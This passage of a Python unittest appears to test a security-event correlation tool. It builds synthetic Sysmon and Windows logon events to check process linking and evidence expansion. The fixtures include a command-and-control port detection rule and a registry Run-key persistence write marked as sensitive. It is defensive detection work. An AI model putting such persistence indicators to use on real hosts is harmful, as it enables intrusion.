            rule_hits=[CandidateHit("fl-2", "universal_rules", "C2_SUSPICIOUS_PORT", 0.90, ("TA0011",), "c2")],
        )
        graph.procs[n1.key] = n1
        graph.procs[n2.key] = n2
        dsu = DisjointSet()
        dsu.find("P:wks-01:p1")
        dsu.find("P:wks-02:p2")
        _bridge_shared_rare_ext_ips(
            graph,
            set(),
            {},
            dsu,
        )
        self.assertEqual(dsu.find("P:wks-01:p1"), dsu.find("P:wks-02:p2"))

        login_ev = NormalizedEvent(
            physical_id="lg-4624",
            filepath="data/H1/sec.xml",
            linenumber=1,
            source_type="win_security",
            host="wks-01",
            timestamp=1000.0,
            event_type="WinSec:4624",
            action="4624",
            logon_id="0xabc123",
            extra={"LogonType": "3"},
        )
        graph.events["lg-4624"] = login_ev
        graph.winsec_4624_by_logon[("wks-01", "0xabc123")].append("lg-4624")
        late_proc = ProcessNode(
            key="wks-01:late",
            host="wks-01",
            image=r"C:\Users\Public\run.exe",
            create_ts=4600.0,
            logon_id="0xabc123",
        )
        collected_logins: list[str] = []
        _add_login_for_node(graph, late_proc, collected_logins, set())
        self.assertIn("lg-4624", collected_logins)

        ev_create = NormalizedEvent(
            physical_id="lc-1",
            filepath="data/H1/sysmon.xml",
            linenumber=10,
            source_type="sysmon",
            host="wks-01",
            timestamp=5000.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Users\Public\imp.exe",
        )
        ev_reg_sens = NormalizedEvent(
            physical_id="lc-reg-sens",
            filepath="data/H1/sysmon.xml",
            linenumber=11,
            source_type="sysmon",
            host="wks-01",
            timestamp=5001.0,
            event_type="Sysmon:13",
            action="13",
            image_path=r"C:\Users\Public\imp.exe",
            target_path=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Persist",
        )
        ev_reg_noise = NormalizedEvent(
            physical_id="lc-reg-noise",
            filepath="data/H1/sysmon.xml",
            linenumber=12,
            source_type="sysmon",
            host="wks-01",
            timestamp=5002.0,
            event_type="Sysmon:13",
            action="13",
            image_path=r"C:\Users\Public\imp.exe",
            target_path=r"HKCU\Software\Microsoft\CTF\Routine",
        )
        ev_rt = NormalizedEvent(
            physical_id="lc-rt",
            filepath="data/H1/sysmon.xml",
            linenumber=13,
            source_type="sysmon",
            host="wks-01",
            timestamp=5003.0,
            event_type="Sysmon:8",
            action="8",
            image_path=r"C:\Users\Public\imp.exe",
        )
        for ev in (ev_create, ev_reg_sens, ev_reg_noise, ev_rt):
            graph.events[ev.physical_id] = ev
        graph.procs["wks-01:imp"] = ProcessNode(
            key="wks-01:imp",
            host="wks-01",
            image=r"C:\Users\Public\imp.exe",
            create_ts=5000.0,
            create_ids=["lc-1"],
            action_ids=["lc-reg-sens", "lc-reg-noise", "lc-rt"],
        )
        basket = EvidenceBasket(graph)
        expanded = basket.expand_exact_lineage(
            ["lc-1"],
            pid_to_proc_key={"lc-1": "wks-01:imp"},
        )
        self.assertIn("lc-reg-sens", expanded)
        self.assertIn("lc-rt", expanded)
        self.assertNotIn("lc-reg-noise", expanded)


if __name__ == "__main__":
    unittest.main()
